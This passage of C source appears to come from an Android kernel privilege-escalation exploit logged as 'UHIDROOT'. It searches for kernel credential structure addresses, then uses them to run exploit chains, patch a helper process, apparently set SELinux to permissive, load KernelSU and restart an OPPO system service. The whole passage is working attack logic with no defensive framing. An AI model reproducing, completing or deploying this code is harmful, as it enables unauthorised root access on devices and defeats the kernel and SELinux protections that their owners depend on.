        if (write(pfd[1], "x", 1) != 1)
            return 3;
        close(pfd[1]);
        usleep(150000);
    }
    sh->stop = 1;
    waitpid(rd, NULL, 0);
    res = sh->res;
    waitpid(child, NULL, WNOHANG);
    UHIDROOT_LOG("[*] child=%d captured pid_hits=%d\n", (int)child, res.pid_hits);

    UHIDROOT_LOG("[*] cache_any=%d cred_any=%d\n", res.cache_any, res.cred_any);
    UHIDROOT_LOG("[*] reads=%lu unaligned=%lu rmin=%lu rmax=%lu\n",
           sh->reads, sh->unaligned, sh->rmin, sh->rmax);
    UHIDROOT_LOG("[*] pid_hits=%d cred_hits=%d blob_hits=%d pairs=%d creds=%d\n",
           res.pid_hits, res.cred_hits, res.blob_hits, res.npairs, res.ncreds);
    for (int i = 0; i < res.nhist; i++)
        UHIDROOT_LOG("[*] type %#x x%d\n", res.hist[i].type, res.hist[i].n);
    for (int i = 0; i < res.ncreds; i++)
        UHIDROOT_LOG("[+] cred[%d]=%#llx\n", i,
               (unsigned long long)res.creds[i]);
    for (int i = 0; i < res.npairs; i++)
        UHIDROOT_LOG("[+] pair[%d] cred=%#llx blob=%#llx\n", i,
               (unsigned long long)res.pair_cred[i],
               (unsigned long long)res.pair_blob[i]);
    for (int i = 0; i < res.navc; i++)
        UHIDROOT_LOG("[+] avc[%d]=%#llx\n", i, res.avc[i]);
    trace_cleanup();
    if (fast_mode && res.npairs > 0) {
        int r = chain_fast((int)child, res.pair_cred[0]);

        chain_rc = r;
        UHIDROOT_LOG("[f] fast rc=%d\n", r);
    } else if (all_mode && res.npairs > 0) {
        int r = chain_all((int)child, res.pair_cred[0]);

        (void)r;
        run_tool("/system/bin/pm", "enable", "com.oplus.exsystemservice");
        run_tool("/system/bin/pm", "unstop", "--user 0 com.oplus.exsystemservice");
        if (modules_live("kernelsu"))
            repair_screenshot();
        UHIDROOT_LOG("[a] chain rc=%d screenshot_ok=%d\n", r,
               file_contains("/data/local/tmp/.shotok", "1"));
        run_tool("/system/bin/pm", "unstop", "--user 0 com.oplus.exsystemservice");
    } else if (patch_mode && res.npairs > 0) {
        int pr = pr_early;

        if (perm_mode && !early_perm)
            pr = stage_permissive();
        patch_agent((int)child, res.pair_cred[0], 1, 1);
        if (perm_mode) {
            printf("KSU_MODE=%d\n", ksu_mode);
            if (pr == 0) {
                printf("KSU_RUN=1\n");
                run_ksu_stage();
            }
        }
    }
    if (engine_run) {
        int live = modules_live("kernelsu");
        int qfd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);

        if (qfd >= 0) {
            if (write(qfd, "q\n", 2) < 0) { /* ignore */ }
            close(qfd);
        }
        for (int i = 0; i < 20; i++) {
            if (waitpid(child, NULL, WNOHANG) == child)
                break;
            usleep(50000);
        }
        kill(child, SIGKILL);
        waitpid(child, NULL, WNOHANG);
        printf(live ? "MODULE_LOADED\n" : "MODULE_MISSING\n");
        printf("DONE\n");
        return (chain_rc == 0 && live) ? 0 : 1;
    }
    if (watch_pid)
        return res.navc > 0 ? 0 : 7;
    if (res.npairs > 0) {
        UHIDROOT_LOG("[+] HELPER=%d CRED=%#llx\n", (int)child,
               (unsigned long long)res.pair_cred[0]);
        UHIDROOT_LOG("[+] CRED DISCOVERY OK\n");
        return 0;
    }
    UHIDROOT_LOG("[-] no cred/blob pair found\n");
    return 5;
}
